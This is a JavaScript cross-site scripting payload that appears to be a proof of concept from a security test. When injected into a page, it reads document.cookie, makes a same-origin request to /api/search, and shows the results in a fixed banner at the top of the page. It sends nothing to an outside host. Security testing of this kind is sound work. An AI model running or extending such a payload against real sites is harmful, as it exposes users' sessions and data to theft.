document.title='GC-SEC-RSC-XSS-IMPACT-20261222';
window.__GC_RSC_XSS__='executed';
(async function(){
  var api='(pending)';
  try { var r=await fetch('/api/search?q=grants'); api='HTTP '+r.status+' bytes='+(await r.text()).length; }
  catch(e){ api='ERR '+e; }
  var d=document.createElement('div');
  d.id='gc-rsc-xss-marker-imp';
  d.textContent='GC-SEC-RSC-XSS-IMPACT-20261222 | origin='+location.origin+' | document.cookie='+document.cookie+' | same-origin GET /api/search -> '+api;
  d.style.cssText='position:fixed;top:0;left:0;right:0;z-index:2147483647;background:#ffee00;color:#000;font:700 13px monospace;padding:8px;text-align:center;border-bottom:3px solid #ff0000';
  document.body.appendChild(d);
})();
